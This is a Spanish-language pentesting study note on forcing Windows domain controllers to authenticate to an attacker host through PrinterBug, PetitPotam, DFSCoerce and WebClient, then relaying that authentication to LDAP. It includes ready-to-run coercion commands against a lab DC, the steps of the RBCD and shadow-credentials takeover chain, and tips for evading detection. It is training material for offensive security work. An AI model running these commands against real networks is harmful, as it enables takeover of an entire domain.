---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Explotacion
Descripción: "Obligar a una máquina (idealmente un DC) a autenticarse contra ti: PrinterBug, PetitPotam, DFSCoerce y el truco de WebClient para saltar a HTTP y relayar a LDAP"
Fecha de actualización: 2026-11-23
Nota previa: "[[21 - Envenenamiento LLMNR y NBT-NS]]"
Nota siguiente: "[[23 - NTLM Relay]]. Las invocaciones de `Coercer` y sus tres modos, en [[67b - Arsenal AD - las invocaciones que importan]]"
Area: "[[AD Ataques de credenciales.base|Ataques de credenciales]]"
---

<mark style="background: #ADCCFFA6;">La coerción de autenticación obliga a una máquina remota —idealmente un DC o un servidor con delegación— a autenticarse contra un host que tú controlas</mark>. Por sí sola no da nada: la víctima se conecta a ti y te entrega su `NetNTLM`, no al revés. Su valor está en lo que haces después con esa autenticación, y ahí es donde se vuelve demoledora. Es el **disparador universal** de las cadenas más limpias a Domain Admin de 2026, porque fuerza a una **cuenta de máquina privilegiada** (la del propio DC, `SYSTEM`) a hablar contigo sin que medie ningún usuario.

> [!tip]+ Coerción y relay son un solo árbol de decisión
> Esta nota es el gatillo; [[23 - NTLM Relay]] es lo que haces con él. Verlos por separado es lo que hace fallar el ataque. El recorrido completo —objetivo → destino → SMB o HTTP → gatillo— está en el lienzo [[Coerción y NTLM Relay - árbol de decisión.excalidraw|Coerción y NTLM Relay — árbol de decisión]].

# El patrón: coerción es solo el gatillo

```mermaid
flowchart LR
    A[Atacante] -->|RPC: MS-RPRN / MS-EFSRPC / MS-DFSNM| V[DC o servidor]
    V -->|NetNTLM de su cuenta de máquina| L[Listener del atacante]
    L --> R{¿Qué haces con la auth?}
    R -->|relay| D1[NTLM Relay → LDAP/ADCS/SMB]
    R -->|capturar| D2[Delegación sin restricciones → TGT del DC]
```

<mark style="background: #FFB8EBA6;">Las cuentas de máquina se autentican solas</mark>: basta pedirle al servicio remoto que "mire un fichero" en una ruta UNC que apunta a ti para que su cuenta `MAQUINA$` te mande su autenticación. Un DC coaccionado es `NT AUTHORITY\SYSTEM` del dominio — por eso coaccionar un DC y relayar su credencial es la vía reina. Las dos salidas son:

- **Coerción → [[23 - NTLM Relay]]**: retransmites esa auth a otro servicio (LDAP para [[37 - Delegación basada en recursos (RBCD)|RBCD]]/shadow creds, el endpoint web de [[42 - Escalada por la CA y sus endpoints (ESC6, ESC7, ESC8, ESC11)|ADCS ESC8]], o SMB).
- **Coerción → [[35 - Delegación sin restricciones (unconstrained)|delegación sin restricciones]]**: si controlas un host con *unconstrained delegation*, coaccionas al DC hacia él y te quedas con su `TGT` cacheado → DCSync.

# Las cuatro familias de coerción

Cada técnica abusa de un protocolo RPC distinto, y <mark style="background: #FFB8EBA6;">cuál funciona depende de qué servicio esté activo en el objetivo</mark> — por eso conviene conocerlas todas y no casarse con PrinterBug:

| Técnica | Protocolo RPC | Función abusada | Requisito en el objetivo |
| --- | --- | --- | --- |
| **PrinterBug** | `MS-RPRN` | `RpcRemoteFindFirstPrinterChangeNotificationEx` | Servicio `Print Spooler` activo |
| **PetitPotam** | `MS-EFSRPC` | `EfsRpcOpenFileRaw` (y otras) | EFSRPC (casi universal) |
| **DFSCoerce** | `MS-DFSNM` | `NetrDfsAddStdRoot` | Rol DFS Namespace (típico en DCs) |
| **ShadowCoerce** | `MS-FSRVP` | `IsPathShadowCopied` | File Server VSS Agent |

<mark style="background: #FF5582A6;">Contra un DC endurecido, PetitPotam y DFSCoerce son los que aguantan</mark>: el `Print Spooler` suele estar deshabilitado en DCs desde el *hardening* de PrintNightmare, pero EFSRPC y DFSN siguen ahí. Todas requieren **una credencial de dominio de bajo privilegio** para el trigger (la variante no autenticada de PetitPotam se cerró con `CVE-2021-36942` en agosto de 2021; el parche solo tapó la invocación anónima, la autenticada sigue viva en 2026).

## Coercer — no pruebes una a una

`Coercer` (p0dalirius) reúne todos los métodos y sondea automáticamente qué funciona contra el objetivo, probando decenas de funciones RPC vulnerables en múltiples *named pipes*:

```shell-session
$ coercer coerce -u user -p 'pass' -d inlanefreight.local -t 172.16.5.5 -l 172.16.5.225
```

Las herramientas de un solo método siguen siendo útiles para disparos quirúrgicos y menos ruidosos:

```shell-session
$ printerbug.py 'inlanefreight.local/user:pass'@172.16.5.5 172.16.5.225   # MS-RPRN
$ python3 PetitPotam.py -u user -p pass -d inlanefreight.local 172.16.5.225 172.16.5.5
$ dfscoerce.py -u user -p pass -d inlanefreight.local 172.16.5.225 172.16.5.5
```

# El problema de SMB vs HTTP (y por qué WebClient lo resuelve)

Aquí está el matiz que separa al que relaya a LDAP del que se estrella. <mark style="background: #ADCCFFA6;">La autenticación coaccionada viaja por **SMB** por defecto</mark>, y una auth de origen SMB **no se puede retransmitir a LDAP**: lleva un `MIC` (Message Integrity Code) que ata el canal, y además el SMB signing —requerido por defecto desde Windows 11 24H2 y Server 2025— mata el relay SMB→SMB. Resultado: con coerción "clásica" solo puedes relayar a ADCS/HTTP (ESC8) o a SMB sin firmar, cada vez más escaso.

La vía que sí sigue viva en 2026 es forzar que la auth salga por **HTTP** en lugar de SMB, usando el servicio **WebClient** (WebDAV):

> [!important]+ WebClient: el relay a LDAP que sobrevive al SMB signing
> <mark style="background: #FFB86CA6;">Una auth de origen HTTP **no** lleva requisito de firma y **sí** se relaya a LDAP/LDAPS</mark> → escribes `msDS-AllowedToActOnBehalfOfOtherIdentity` ([[37 - Delegación basada en recursos (RBCD)|RBCD]]) o un `msDS-KeyCredentialLink` (shadow creds) sobre la propia cuenta de máquina coaccionada y la tomas. Para ello el objetivo debe tener el servicio `WebClient` corriendo; está activo por defecto en **estaciones** (no en servidores), pero <mark style="background: #8000E1A6;">se puede **arrancar en remoto** vía el Service Control Manager</mark> aunque esté parado. El trigger apunta a una ruta WebDAV (`\\attacker@80\x` o `\\attacker@SSL@443\x`) en lugar de un UNC SMB normal. El nombre del listener debe resolverse como *intranet zone* (NetBIOS o sin puntos → combínalo con `mitm6` o un registro ADIDNS). Documentado por SpecterOps, *Escaping the Confines of Port 445* (2025).

Coercer soporta el disparo HTTP directamente (`--auth-type http` / `--filter-method-name`), de modo que coacción + WebClient + `ntlmrelayx -t ldaps://dc` es la receta RBCD contra una máquina en la que tienes `GenericWrite` indirecto vía su propia autenticación.

# Detección y OPSEC

> [!warning]+ Qué delata la coerción
> El trigger deja una **llamada RPC** al objetivo (`MS-RPRN`/`MS-EFSRPC`/`MS-DFSNM`) y, sobre todo, un **`4624` en tu listener desde la cuenta de máquina del DC** — un DC autenticándose contra un host arbitrario de la red es una anomalía de alta fidelidad que `Microsoft Defender for Identity` modela de serie. No barras con Coercer si no hace falta: un `PetitPotam` de un solo método es mucho más silencioso que sondear 50 funciones RPC. La OPSEC completa (qué pipes evitar, ritmo) está en [[66 - Detección y evasión en AD]] y [[68 - OPSEC en AD - el modelo de detección y el mindset]].

> [!info]+ Fuentes
> [SpecterOps — Escaping the Confines of Port 445 (2025)](https://specterops.io/blog/2025/07/24/escaping-the-confines-of-port-445-ntlm-relay/), [Praetorian — DFSCoerce](https://www.praetorian.com/blog/how-to-leverage-dfscoerce/), [MSRC — CVE-2021-36942 (PetitPotam)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-36942), [p0dalirius/Coercer](https://github.com/p0dalirius/Coercer). El uso de la auth coaccionada, en [[23 - NTLM Relay]]; la captura vía delegación, en [[35 - Delegación sin restricciones (unconstrained)]].
